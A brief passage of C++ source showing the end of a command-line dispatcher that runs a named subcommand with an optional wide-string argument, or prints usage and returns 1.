        if (args[0] == item.name) {
            return item.run(args.size() > 1 ? std::wstring_view(args[1])
                                            : std::wstring_view{});
        }
    }

    usage();
    return 1;
}


